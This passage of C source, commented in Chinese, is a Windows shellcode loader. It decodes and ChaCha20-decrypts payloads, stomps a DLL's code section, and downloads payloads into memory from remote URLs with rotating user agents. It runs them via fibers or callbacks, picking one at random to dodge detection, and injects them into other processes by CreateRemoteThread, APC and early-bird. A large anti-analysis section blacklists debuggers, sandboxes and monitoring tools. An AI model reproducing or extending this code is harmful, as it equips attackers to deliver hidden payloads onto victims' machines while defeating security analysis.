    fnVirtualProtect vProt = (fnVirtualProtect)R(k32, "VirtualProtect");
    if (!lla || !vProt) return NULL;

    HMODULE mod = lla(g_stomp_dll);
    if (!mod) { logf_("[E4] %s 加载失败", g_stomp_dll); return NULL; }

    int n = 0;
    IMAGE_SECTION_HEADER *sec = pe_sections((BYTE *)mod, &n);
    if (!sec) return NULL;
    for (int i = 0; i < n; i++) {
        if (!(sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        SIZE_T sz = sec[i].SizeOfRawData ? sec[i].SizeOfRawData : sec[i].Misc.VirtualSize;
        if (sz < need) continue;
        BYTE *dst = (BYTE *)mod + sec[i].VirtualAddress;
        DWORD old = 0;
        if (!vProt(dst, need, PAGE_READWRITE, &old)) continue;
        *avail = sz;
        logf_("[E4] 踩踏 %s .text @ %p (可用 %lu)", g_stomp_dll, (void *)dst, (unsigned long)sz);
        return dst;
    }
    logf_("[E4] %s 无可用的可执行节(需 %lu)", g_stomp_dll, (unsigned long)need);
    return NULL;
}
#endif
static int hexval(int c)
{
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

static int uuid_decode(const char *s, BYTE out[16])
{
    int groups[5] = {8, 4, 4, 4, 12};
    BYTE tmp[16];
    int n = 0;
    for (int g = 0; g < 5; g++) {
        for (int i = 0; i < groups[g]; i += 2) {
            int hi = hexval(s[0]), lo = hexval(s[1]);
            if (hi < 0 || lo < 0) return 0;
            tmp[n++] = (BYTE)((hi << 4) | lo);
            s += 2;
        }
        if (g < 4) { if (*s != '-') return 0; s++; }
    }
    out[0] = tmp[3]; out[1] = tmp[2]; out[2] = tmp[1]; out[3] = tmp[0];
    out[4] = tmp[5]; out[5] = tmp[4];
    out[6] = tmp[7]; out[7] = tmp[6];
    for (int i = 8; i < 16; i++) out[i] = tmp[i];
    return 1;
}

/* ------- Base64 / Base32 解码 (忽略非字母表字符, 自动跳过 '=' 与换行) ------- */
#if defined(ENC_B64)
static size_t b64_decode(const char *in, size_t n, BYTE *out)
{
    static const char *A =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    int rev[256];
    for (int i = 0; i < 256; i++) rev[i] = -1;
    for (int i = 0; i < 64; i++) rev[(unsigned char)A[i]] = i;
    unsigned long buf = 0;
    int bits = 0;
    size_t o = 0;
    for (size_t i = 0; i < n; i++) {
        int v = rev[(unsigned char)in[i]];
        if (v < 0) continue;
        buf = (buf << 6) | (unsigned long)v;
        bits += 6;
        if (bits >= 8) { bits -= 8; out[o++] = (BYTE)((buf >> bits) & 0xFF); }
    }
    return o;
}
#endif

#if defined(ENC_B32)
static size_t b32_decode(const char *alpha, const char *in, size_t n, BYTE *out)
{
    int rev[256];
    for (int i = 0; i < 256; i++) rev[i] = -1;
    for (int i = 0; i < 32; i++) rev[(unsigned char)alpha[i]] = i;
    unsigned long buf = 0;
    int bits = 0;
    size_t o = 0;
    for (size_t i = 0; i < n; i++) {
        int v = rev[(unsigned char)in[i]];
        if (v < 0) continue;
        buf = (buf << 5) | (unsigned long)v;
        bits += 5;
        if (bits >= 8) { bits -= 8; out[o++] = (BYTE)((buf >> bits) & 0xFF); }
    }
    return o;
}
#endif

static BYTE *read_whole(const char *path, size_t *out_len)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    fseek(f, 0, SEEK_END);
    long n = ftell(f);
    fseek(f, 0, SEEK_SET);
    if (n <= 0) { fclose(f); return NULL; }
    BYTE *buf = (BYTE *)malloc((size_t)n);
    if (!buf) { fclose(f); return NULL; }
    size_t rd = fread(buf, 1, (size_t)n, f);
    fclose(f);
    *out_len = rd;
    return buf;
}

static int looks_text(const BYTE *b, size_t n)
{
    size_t chk = n < 512 ? n : 512, ok = 0;
    for (size_t i = 0; i < chk; i++)
        if (b[i] == '\n' || b[i] == '\t' || (b[i] >= 32 && b[i] < 127)) ok++;
    return chk && (ok * 100 / chk) > 90;
}

/* 解析出明文 payload (文件传参版) */
static BYTE *load_file_payload(const char *path, size_t *out_len)
{
    size_t len = 0;
    BYTE *raw = read_whole(path, &len);
    if (!raw) return NULL;
    if (!looks_text(raw, len)) { *out_len = len; return raw; }

    BYTE *out = (BYTE *)malloc(len + 1);
    size_t n = 0;
    for (size_t i = 0; i + 3 < len; i++) {
        if ((raw[i] == '\\' || raw[i] == '0') &&
            (raw[i + 1] == 'x' || raw[i + 1] == 'X')) {
            int hi = hexval(raw[i + 2]), lo = hexval(raw[i + 3]);
            if (hi >= 0 && lo >= 0) { out[n++] = (BYTE)((hi << 4) | lo); i += 3; }
        }
    }
    if (n == 0) {
        int hi = -1;
        for (size_t i = 0; i < len; i++) {
            int c = raw[i];
            if (c == '0' && i + 1 < len && (raw[i+1] == 'x' || raw[i+1] == 'X')) { i++; continue; }
            int v = hexval(c);
            if (v < 0) continue;
            if (hi < 0) hi = v; else { out[n++] = (BYTE)((hi << 4) | v); hi = -1; }
        }
    }
    free(raw);
    *out_len = n;
    return out;
}

/* ===================================================================== *
 *  [T6] 反调试 / 反沙箱                                                 *
 * ===================================================================== */
typedef BOOL (WINAPI *pIsDebuggerPresent)(void);
typedef BOOL (WINAPI *pGlobalMemoryStatusEx)(LPMEMORYSTATUSEX);
typedef void (WINAPI *pGetSystemInfo)(LPSYSTEM_INFO);

/* --------------------------------------------------------------------- *
 *  反分析 v2：在 v1 的四项之外补 CPU/进程/窗口/空闲检测。
 *  所有 API 仍然走 PEB+DJB2 动态解析，不新增 IAT 特征。
 * --------------------------------------------------------------------- */

static int cpu_hypervisor(void)
{
#if defined(__x86_64__) || defined(__i386__) || defined(_M_X64) || defined(_M_IX86)
    unsigned int a = 1, b = 0, c = 0, d = 0;
#if defined(_MSC_VER)
    int regs[4];
    __cpuid(regs, 1);
    c = (unsigned int)regs[2];
#else
    __asm__ __volatile__("cpuid" : "=a"(a), "=b"(b), "=c"(c), "=d"(d) : "a"(1), "c"(0));
#endif
    (void)a; (void)b; (void)d;
    return (int)((c >> 31) & 1);      /* ECX[31] = hypervisor present */
#else
    return 0;
#endif
}

static int wcs_has_ci(const WCHAR *hay, const WCHAR *needle)
{
    if (!hay || !needle || !*needle) return 0;
    for (const WCHAR *p = hay; *p; p++) {
        const WCHAR *a = p, *b = needle;
        while (*a && *b) {
            WCHAR x = *a, y = *b;
            if (x >= L'A' && x <= L'Z') x = (WCHAR)(x + 32);
            if (y >= L'A' && y <= L'Z') y = (WCHAR)(y + 32);
            if (x != y) break;
            a++; b++;
        }
        if (!*b) return 1;
    }
    return 0;
}

static const WCHAR *g_tool_blacklist[] = {
    L"x64dbg", L"x32dbg", L"ollydbg", L"windbg", L"ida64", L"ida32",
    L"ghidra", L"procmon", L"procexp", L"processhacker", L"wireshark",
    L"fiddler", L"httpdebugger", L"charles", L"sandboxie", L"cuckoo",
    L"vmtoolsd", L"vboxservice", L"vboxtray", L"qemu-ga", L"pestudio",
    L"dnspy", L"ilspy", L"frida", L"hookshark", L"regmon", L"filemon",
};

static int process_blacklisted(HMODULE k32)
{
    typedef HANDLE (WINAPI *fnCTS)(DWORD, DWORD);
    typedef BOOL (WINAPI *fnP32F)(HANDLE, LPPROCESSENTRY32W);
    typedef BOOL (WINAPI *fnP32N)(HANDLE, LPPROCESSENTRY32W);
    typedef BOOL (WINAPI *fnCH)(HANDLE);
    fnCTS cts = (fnCTS)R(k32, "CreateToolhelp32Snapshot");
    fnP32F f = (fnP32F)R(k32, "Process32FirstW");
    fnP32N n = (fnP32N)R(k32, "Process32NextW");
    fnCH ch = (fnCH)R(k32, "CloseHandle");
    if (!cts || !f || !n || !ch) return 0;

    HANDLE s = cts(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe;
    memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(pe);
    int hit = 0;
    if (f(s, &pe)) {
        do {
            for (unsigned i = 0; i < sizeof(g_tool_blacklist) / sizeof(g_tool_blacklist[0]); i++) {
                if (wcs_has_ci(pe.szExeFile, g_tool_blacklist[i])) {
                    logf_("[T6] blacklisted process: %ls", pe.szExeFile);
                    hit = 1;
                    break;
                }
            }
            if (hit) break;
        } while (n(s, &pe));
    }
    ch(s);
    return hit;
}

static int (WINAPI *g_get_window_text)(HWND, LPWSTR, int) = NULL;

static BOOL CALLBACK enum_window_cb(HWND hwnd, LPARAM lp)
{
    (void)lp;
    if (!g_get_window_text) return TRUE;
    WCHAR title[256];
    title[0] = 0;
    if (g_get_window_text(hwnd, title, 256) <= 0) return TRUE;
    static const WCHAR *bad[] = {
        L"Process Monitor", L"Process Explorer", L"Wireshark", L"x64dbg",
        L"x32dbg", L"OllyDbg", L"WinDbg", L"Immunity Debugger", L"IDA",
        L"Ghidra", L"Fiddler", L"HTTP Debugger", L"Sandboxie", L"Frida",
    };
    for (unsigned i = 0; i < sizeof(bad) / sizeof(bad[0]); i++) {
        if (wcs_has_ci(title, bad[i])) {
            logf_("[T6] blacklisted window: %ls", title);
            return FALSE;
        }
    }
    return TRUE;
}

static int window_blacklisted(HMODULE k32)
{
    typedef BOOL (WINAPI *fnEW)(WNDENUMPROC, LPARAM);
    fnEW ew = (fnEW)R(k32, "EnumWindows");
    g_get_window_text = (int (WINAPI *)(HWND, LPWSTR, int))R(k32, "GetWindowTextW");
    if (!ew || !g_get_window_text) return 0;
    return ew(enum_window_cb, 0) == FALSE;
}

static int idle_suspicious(HMODULE k32)
{
    typedef ULONGLONG (WINAPI *fnGTC64)(void);
    typedef BOOL (WINAPI *fnGLII)(PLASTINPUTINFO);
    fnGTC64 gtc = (fnGTC64)R(k32, "GetTickCount64");
    fnGLII glii = (fnGLII)R(k32, "GetLastInputInfo");
    if (!gtc || !glii) return 0;
    LASTINPUTINFO li;
    li.cbSize = sizeof(li);
    if (!glii(&li)) return 0;
    ULONGLONG up = gtc();
    ULONGLONG idle = up - (ULONGLONG)li.dwTime;
    /* 开机超过 10 分钟、但 10 分钟内没有任何输入 —— 典型无人值守沙箱。 */
    if (up > 10ULL * 60 * 1000 && idle > 10ULL * 60 * 1000) {
        logf_("[T6] idle %llu ms (uptime %llu)", idle, up);
        return 1;
    }
    return 0;
}

/* 反分析遇到可疑环境时的编译期默认动作:
 *   0 = 仅记录并继续(旧行为, 沙箱里照跑)
 *   1 = 退出
 * 运行期可用环境变量 LDR_STRICT=1 强制开启, 不受此值影响。 */
#ifndef ANTI_STRICT_DEFAULT
#define ANTI_STRICT_DEFAULT 0
#endif

static int anti_analysis(HMODULE k32)
{
    int suspect = 0, strict = 0;
    char env[8] = {0};
    if (GetEnvironmentVariableA("LDR_STRICT", env, sizeof(env)) && env[0] == '1')
        strict = 1;
    if (get_peb()->BeingDebugged) { suspect = 1; logf_("[T6] BeingDebugged"); }
    pIsDebuggerPresent dbg = (pIsDebuggerPresent)R(k32, "IsDebuggerPresent");
    if (dbg && dbg()) { suspect = 1; logf_("[T6] IsDebuggerPresent"); }
    pGlobalMemoryStatusEx gms = (pGlobalMemoryStatusEx)R(k32, "GlobalMemoryStatusEx");
    if (gms) {
        MEMORYSTATUSEX ms; ms.dwLength = sizeof(ms);
        if (gms(&ms)) {
            logf_("[T6] RAM = %llu MB", (unsigned long long)(ms.ullTotalPhys >> 20));
            if (ms.ullTotalPhys < (2ULL*1024*1024*1024)) { suspect = 1; logf_("[T6] low RAM"); }
        }
    }
    pGetSystemInfo gsi = (pGetSystemInfo)R(k32, "GetSystemInfo");
    if (gsi) {
        SYSTEM_INFO si; gsi(&si);
        logf_("[T6] CPU = %lu", (unsigned long)si.dwNumberOfProcessors);
        if (si.dwNumberOfProcessors <= 1) { suspect = 1; logf_("[T6] single CPU"); }
    }
    if (cpu_hypervisor()) { suspect = 1; logf_("[T6] hypervisor present"); }
    if (process_blacklisted(k32)) { suspect = 1; }
    if (window_blacklisted(k32)) { suspect = 1; }
    if (idle_suspicious(k32)) { suspect = 1; }

    /* 旧行为: 检测到可疑环境只打印日志, strict=0 时永远 return 1(继续执行)
     * —— 等于"检测了但不行动", 沙箱里照跑不误。
     * 现在保留运行期 LDR_STRICT 开关, 并额外提供编译期默认值
     * (ANTI_STRICT), 便于把"遇到可疑环境就退出"固化进产物。 */
    if (suspect) {
        logf_("[T6] suspicious (strict=%d) -- %s",
              strict, (strict || ANTI_STRICT_DEFAULT) ? "退出" : "默认继续");
    }
    return (strict || ANTI_STRICT_DEFAULT) ? !suspect : 1;
}

/* ===================================================================== *
 *  执行方式                                                             *
 * ===================================================================== */
#if defined(USE_REMOTE)
/* --------------------------------------------------------------------- *
 *  远程加载: WinINet 下载到内存 (不落盘)                                *
 * --------------------------------------------------------------------- */
typedef void *HINET_T;
typedef HINET_T (WINAPI *fnInternetOpenA)(LPCSTR, DWORD, LPCSTR, LPCSTR, DWORD);
typedef HINET_T (WINAPI *fnInternetOpenUrlA)(HINET_T, LPCSTR, LPCSTR, DWORD, DWORD, DWORD_PTR);
typedef BOOL    (WINAPI *fnInternetReadFile)(HINET_T, LPVOID, DWORD, LPDWORD);
typedef BOOL    (WINAPI *fnInternetCloseHandle)(HINET_T);

#define INTERNET_OPEN_TYPE_PRECONFIG   0
#define INTERNET_FLAG_RELOAD           0x80000000
#define INTERNET_FLAG_NO_CACHE_WRITE   0x04000000
#define INTERNET_FLAG_NO_UI            0x00000200

static BYTE *download_one(HMODULE k32, const char *url, const char *ua, size_t *out_len)
{
    typedef HMODULE (WINAPI *fnLLA)(LPCSTR);
    fnLLA lla = (fnLLA)R(k32, "LoadLibraryA");
    if (!lla) return NULL;
    HMODULE wi = lla("wininet.dll");
    if (!wi) { logf_("[R] wininet.dll 加载失败"); return NULL; }

    fnInternetOpenA        pOpen  = (fnInternetOpenA)api_by_hash(wi, djb2("InternetOpenA"));
    fnInternetOpenUrlA     pUrl   = (fnInternetOpenUrlA)api_by_hash(wi, djb2("InternetOpenUrlA"));
    fnInternetReadFile     pRead  = (fnInternetReadFile)api_by_hash(wi, djb2("InternetReadFile"));
    fnInternetCloseHandle  pClose = (fnInternetCloseHandle)api_by_hash(wi, djb2("InternetCloseHandle"));
    if (!pOpen || !pUrl || !pRead || !pClose) { logf_("[R] wininet API 解析失败"); return NULL; }

    logf_("[R] GET %s", url);
    HINET_T h = pOpen(ua, INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!h) { logf_("[R] InternetOpen 失败"); return NULL; }

    HINET_T r = pUrl(h, url, NULL, 0,
                     INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE |
                     INTERNET_FLAG_NO_UI, 0);
    if (!r) { logf_("[R] 打开 URL 失败 (%lu)", (unsigned long)GetLastError()); pClose(h); return NULL; }

    size_t cap = 1 << 16, len = 0;
    BYTE *buf = (BYTE *)malloc(cap);
    if (!buf) { pClose(r); pClose(h); return NULL; }

    DWORD got = 0;
    for (;;) {
        if (len + 4096 > cap) {
            cap *= 2;
            BYTE *nb = (BYTE *)realloc(buf, cap);
            if (!nb) { free(buf); pClose(r); pClose(h); return NULL; }
            buf = nb;
        }
        if (!pRead(r, buf + len, 4096, &got) || got == 0) break;
        len += got;
    }
    pClose(r);
    pClose(h);
    logf_("[R] 下载完成: %lu bytes", (unsigned long)len);
    if (len < 16 || buf[0] == '<' || (len > 4 && memcmp(buf, "HTTP", 4) == 0)) {
        logf_("[R] 返回内容不像载荷 (首字节 0x%02X) -- 检查 URL 是否指向上传的 .payload",
              len ? buf[0] : 0);
        free(buf);
        return NULL;
    }
    logf_("[R] 头部: %02X %02X %02X %02X %02X %02X %02X %02X",
          buf[0], buf[1], buf[2], buf[3], buf[4], buf[5], buf[6], buf[7]);
    *out_len = len;
    return buf;
}

/* 多 URL：g_remote_url 里用 '|' 分隔，按顺序尝试；每个 URL 重试 2 次。
 * UA 从池里按 GetTickCount 选，避免所有样本同一个固定 UA。 */
static BYTE *download_to_memory(HMODULE k32, const char *url, size_t *out_len)
{
    static const char *uas[] = {
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Edg/124.0.0.0 Safari/537.36",
    };
    const char *ua = uas[GetTickCount() % 3];
    char one[768];
    const char *p = url;
    while (p && *p) {
        const char *bar = strchr(p, '|');
        size_t n = bar ? (size_t)(bar - p) : strlen(p);
        if (n > 0 && n < sizeof(one)) {
            memcpy(one, p, n);
            one[n] = 0;
            for (int attempt = 0; attempt < 2; attempt++) {
                size_t got = 0;
                BYTE *b = download_one(k32, one, ua, &got);
                if (b) { *out_len = got; return b; }
                logf_("[R] 重试 %s (%d/2)", one, attempt + 1);
            }
        }
        p = bar ? bar + 1 : NULL;
    }
    return NULL;
}

/* 侧载 URL: exe 同目录放一个 payload.url 即可临时改地址, 免重新生成 */
static int read_url_sidecar(HMODULE k32, char *out, size_t cap)
{
    typedef DWORD (WINAPI *fnGetModuleFileNameA)(HMODULE, LPSTR, DWORD);
    fnGetModuleFileNameA gmf = (fnGetModuleFileNameA)R(k32, "GetModuleFileNameA");
    if (!gmf) return 0;
    char path[512];
    DWORD n = gmf(NULL, path, (DWORD)sizeof(path));
    if (n == 0 || n >= sizeof(path)) return 0;
    for (int i = (int)n - 1; i >= 0; i--)
        if (path[i] == '\\' || path[i] == '/') { path[i + 1] = 0; break; }

    const char *suffix = "payload.url";
    size_t pl = strlen(path), sl = strlen(suffix);
    if (pl + sl + 1 >= sizeof(path)) return 0;
    memcpy(path + pl, suffix, sl + 1);

    FILE *f = fopen(path, "r");
    if (!f) return 0;
    if (!fgets(out, (int)cap, f)) { fclose(f); return 0; }
    fclose(f);
    size_t l = strlen(out);
    while (l && (out[l - 1] == '\n' || out[l - 1] == '\r' ||
                 out[l - 1] == ' '  || out[l - 1] == '\t'))
        out[--l] = 0;
    return l > 0;
}
#endif /* USE_REMOTE */

typedef LPVOID (WINAPI *pConvertThreadToFiber)(LPVOID);
typedef LPVOID (WINAPI *pCreateFiber)(SIZE_T, LPTHREAD_START_ROUTINE, LPVOID);
typedef void   (WINAPI *pSwitchToFiber)(LPVOID);
typedef int    (WINAPI *pEnumFontFamiliesExW)(HDC, LPLOGFONTW, FONTENUMPROCW, LPARAM, DWORD);
typedef HMODULE(WINAPI *pLoadLibraryA)(LPCSTR);

static void exec_payload(HMODULE k32, void *exec, const char *mode)
{
    /* auto: 运行期在 direct/fiber/callback 里随机选一条，避免所有样本
     * 落在同一个调用栈特征上；某种 API 缺失时顺序回退。 */
    if (strcmp(mode, "auto") == 0) {
        static const char *pool[] = {"fiber", "callback", "direct"};
        mode = pool[GetTickCount() % 3];
        logf_("[E] auto -> %s", mode);
    }

    if (strcmp(mode, "fiber") == 0) {
        pConvertThreadToFiber ctf = (pConvertThreadToFiber)R(k32, "ConvertThreadToFiber");
        pCreateFiber crf = (pCreateFiber)R(k32, "CreateFiber");
        pSwitchToFiber stf = (pSwitchToFiber)R(k32, "SwitchToFiber");
        if (ctf && crf && stf) {
            void *mf = ctf(NULL);
            void *wf = crf(0, (LPTHREAD_START_ROUTINE)exec, NULL);
            if (!wf) fatal("CreateFiber failed");
            stf(wf);
            if (mf) stf(mf);
            logf_("[E] fiber returned");
            return;
        }
        logf_("[E] fiber api missing -> direct");
    }

    if (strcmp(mode, "callback") == 0) {
        pLoadLibraryA lla = (pLoadLibraryA)R(k32, "LoadLibraryA");
        if (!lla) fatal("LoadLibraryA resolve failed");
        unsigned pick = GetTickCount() % 3;
        if (pick == 0) {
            pEnumFontFamiliesExW efe = (pEnumFontFamiliesExW)
                api_by_hash(lla("gdi32.dll"), djb2("EnumFontFamiliesExW"));
            if (efe) {
                LOGFONTW lf; memset(&lf, 0, sizeof(lf));
                efe((HDC)NULL, &lf, (FONTENUMPROCW)exec, 0, 0);
                logf_("[E] callback(enumfont) returned");
                return;
            }
        } else if (pick == 1) {
            typedef BOOL (WINAPI *pEnumWindows)(WNDENUMPROC, LPARAM);
            pEnumWindows ew = (pEnumWindows)R(k32, "EnumWindows");
            if (ew) {
                ew((WNDENUMPROC)exec, 0);
                logf_("[E] callback(enumwindows) returned");
                return;
            }
        } else {
            typedef BOOL (WINAPI *pCTQT)(PHANDLE, HANDLE, WAITORTIMERCALLBACK, PVOID, DWORD, DWORD, ULONG);
            pCTQT ctqt = (pCTQT)R(k32, "CreateTimerQueueTimer");
            if (ctqt) {
                HANDLE t = NULL;
                if (ctqt(&t, NULL, (WAITORTIMERCALLBACK)exec, NULL, 0, 0, 0)) {
                    typedef void (WINAPI *pSleep2)(DWORD);
                    pSleep2 slp = (pSleep2)R(k32, "Sleep");
                    if (slp) slp(10000);
                    logf_("[E] callback(timer) returned");
                    return;
                }
            }
        }
        logf_("[E] callback unavailable -> direct");
    }

    ((void (*)(void))exec)();
    logf_("[E] direct call returned");
}


/* ===================================================================== *
 *  ChaCha20 (RFC 7539) —— 替代单字节 XOR。                              *
 *  32 字节 key + 12 字节 nonce, counter 从 0 开始。                     *
 * ===================================================================== */
#if defined(ENC_CHACHA)
static unsigned int rotl32(unsigned int x, int n) { return (x << n) | (x >> (32 - n)); }
static void cc_qr(unsigned int *s, int a, int b, int c, int d)
{
    s[a] += s[b]; s[d] ^= s[a]; s[d] = rotl32(s[d], 16);
    s[c] += s[d]; s[b] ^= s[c]; s[b] = rotl32(s[b], 12);
    s[a] += s[b]; s[d] ^= s[a]; s[d] = rotl32(s[d], 8);
    s[c] += s[d]; s[b] ^= s[c]; s[b] = rotl32(s[b], 7);
}
static unsigned int rd32(const unsigned char *p)
{
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8) |
           ((unsigned int)p[2] << 16) | ((unsigned int)p[3] << 24);
}
static void chacha_block(unsigned int out[16], const unsigned char key[32],
                         const unsigned char nonce[12], unsigned int counter)
{
    unsigned int s[16];
    s[0] = 0x61707865; s[1] = 0x3320646e; s[2] = 0x79622d32; s[3] = 0x6b206574;
    for (int i = 0; i < 8; i++) s[4 + i] = rd32(key + i * 4);
    s[12] = counter;
    for (int i = 0; i < 3; i++) s[13 + i] = rd32(nonce + i * 4);
    for (int i = 0; i < 16; i++) out[i] = s[i];
    for (int i = 0; i < 10; i++) {
        cc_qr(out, 0, 4, 8, 12);  cc_qr(out, 1, 5, 9, 13);
        cc_qr(out, 2, 6, 10, 14); cc_qr(out, 3, 7, 11, 15);
        cc_qr(out, 0, 5, 10, 15); cc_qr(out, 1, 6, 11, 12);
        cc_qr(out, 2, 7, 8, 13);  cc_qr(out, 3, 4, 9, 14);
    }
    for (int i = 0; i < 16; i++) out[i] += s[i];
}
void chacha20_apply(BYTE *data, size_t len, const BYTE *key, const BYTE *nonce)
{
    unsigned int ks[16];
    for (size_t off = 0, ctr = 0; off < len; off += 64, ctr++) {
        chacha_block(ks, key, nonce, (unsigned int)ctr);
        size_t n = len - off < 64 ? len - off : 64;
        for (size_t i = 0; i < n; i++) {
            data[off + i] ^= (BYTE)((ks[i / 4] >> (8 * (i % 4))) & 0xFF);
        }
    }
}
#endif

/* ===================================================================== *
 *  远程注入 (v1.4)                                                      *
 *  - INJECT_REMOTE   : 找已有进程, CreateRemoteThread                   *
 *  - INJECT_APC      : 找已有进程的线程, QueueUserAPC                   *
 *  - INJECT_EARLYBIRD: 挂起启动新进程, APC 后 Resume                    *
 *  三者都要求 embed 源里提供 g_inject_target。                          *
 * ===================================================================== */
#if defined(INJECT_REMOTE) || defined(INJECT_APC) || defined(INJECT_EARLYBIRD)
extern "C" const char *g_inject_target;

static void to_wide(const char *s, WCHAR *out, int cap)
{
    int i = 0;
    for (; s[i] && i < cap - 1; i++) out[i] = (WCHAR)(unsigned char)s[i];
    out[i] = 0;
}

static DWORD find_pid(HMODULE k32, const char *name)
{
    typedef HANDLE (WINAPI *fnCTS)(DWORD, DWORD);
    typedef BOOL (WINAPI *fnP32F)(HANDLE, LPPROCESSENTRY32W);
    typedef BOOL (WINAPI *fnP32N)(HANDLE, LPPROCESSENTRY32W);
    typedef BOOL (WINAPI *fnCH)(HANDLE);
    fnCTS cts = (fnCTS)R(k32, "CreateToolhelp32Snapshot");
    fnP32F f = (fnP32F)R(k32, "Process32FirstW");
    fnP32N n = (fnP32N)R(k32, "Process32NextW");
    fnCH ch = (fnCH)R(k32, "CloseHandle");
    if (!cts || !f || !n || !ch) return 0;
    WCHAR want[128];
    to_wide(name, want, 128);
    HANDLE s = cts(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe; memset(&pe, 0, sizeof(pe)); pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (f(s, &pe)) {
        do {
            if (wcs_has_ci(pe.szExeFile, want)) { pid = pe.th32ProcessID; break; }
        } while (n(s, &pe));
    }
    ch(s);
    return pid;
}

static int inject_payload(HMODULE k32, void *buf, size_t len)
{
    typedef HANDLE (WINAPI *fnOP)(DWORD, BOOL, DWORD);
    typedef LPVOID (WINAPI *fnVAE)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL   (WINAPI *fnWPM)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T *);
    typedef HANDLE (WINAPI *fnCRT)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    typedef BOOL   (WINAPI *fnCH)(HANDLE);
    typedef BOOL   (WINAPI *fnCP)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    typedef DWORD  (WINAPI *fnResume)(HANDLE);
    typedef DWORD  (WINAPI *fnQueueAPC)(PAPCFUNC, HANDLE, ULONG_PTR);

    fnOP op = (fnOP)R(k32, "OpenProcess");
    fnVAE vae = (fnVAE)R(k32, "VirtualAllocEx");
    fnWPM wpm = (fnWPM)R(k32, "WriteProcessMemory");
    fnCRT crt = (fnCRT)R(k32, "CreateRemoteThread");
    fnCP cp = (fnCP)R(k32, "CreateProcessA");
    fnResume resume = (fnResume)R(k32, "ResumeThread");
    fnQueueAPC qapc = (fnQueueAPC)R(k32, "QueueUserAPC");
    if (!op || !vae || !wpm || !qapc) { logf_("[I] inject api missing"); return 0; }

    HANDLE proc = NULL, thread = NULL;
    int created = 0;
    DWORD pid = 0;

#if defined(INJECT_EARLYBIRD)
    if (!cp || !resume || !crt) { logf_("[I] earlybird api missing"); return 0; }
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si)); si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));
    if (!cp(g_inject_target, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED,
            NULL, NULL, &si, &pi)) {
        logf_("[I] CreateProcess(%s) failed %lu", g_inject_target, (unsigned long)GetLastError());
        return 0;
    }
    proc = pi.hProcess; thread = pi.hThread; created = 1; pid = pi.dwProcessId;
    logf_("[I] earlybird: %s pid=%lu (suspended)", g_inject_target, (unsigned long)pid);
#else
    pid = find_pid(k32, g_inject_target);
    if (!pid) { logf_("[I] target process not found: %s", g_inject_target); return 0; }
    proc = op(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!proc) { logf_("[I] OpenProcess(%lu) failed %lu", (unsigned long)pid, (unsigned long)GetLastError()); return 0; }
    logf_("[I] target %s pid=%lu", g_inject_target, (unsigned long)pid);
#endif

    void *remote = vae(proc, NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remote) { logf_("[I] VirtualAllocEx failed"); if (created) { fnCH ch = (fnCH)R(k32, "CloseHandle"); if (ch) { ch(proc); ch(thread); } } else { fnCH ch = (fnCH)R(k32, "CloseHandle"); if (ch) ch(proc); } return 0; }
    SIZE_T wrote = 0;
    if (!wpm(proc, remote, buf, len, &wrote) || wrote != len) {
        logf_("[I] WriteProcessMemory %lu/%lu", (unsigned long)wrote, (unsigned long)len);
    }

#if defined(INJECT_EARLYBIRD)
    if (!qapc((PAPCFUNC)remote, thread, 0)) {
        logf_("[I] QueueUserAPC failed %lu", (unsigned long)GetLastError());
    } else if (resume(thread) == (DWORD)-1) {
        logf_("[I] ResumeThread failed");
    } else {
        logf_("[I] earlybird injected @ %p", remote);
    }
#elif defined(INJECT_APC)
    {
        typedef HANDLE (WINAPI *fnCTS2)(DWORD, DWORD);
        typedef BOOL (WINAPI *fnT32F)(HANDLE, LPTHREADENTRY32);
        typedef BOOL (WINAPI *fnT32N)(HANDLE, LPTHREADENTRY32);
        typedef HANDLE (WINAPI *fnOT)(DWORD, BOOL, DWORD);
        fnCTS2 cts = (fnCTS2)R(k32, "CreateToolhelp32Snapshot");
        fnT32F tf = (fnT32F)R(k32, "Thread32First");
        fnT32N tn = (fnT32N)R(k32, "Thread32Next");
        fnOT ot = (fnOT)R(k32, "OpenThread");
        int queued = 0;
        if (cts && tf && tn && ot) {
            HANDLE s = cts(TH32CS_SNAPTHREAD, 0);
            if (s != INVALID_HANDLE_VALUE) {
                THREADENTRY32 te; memset(&te, 0, sizeof(te)); te.dwSize = sizeof(te);
                if (tf(s, &te)) {
                    do {
                        if (te.th32OwnerProcessID != pid) continue;
                        HANDLE th = ot(THREAD_SET_CONTEXT, FALSE, te.th32ThreadID);
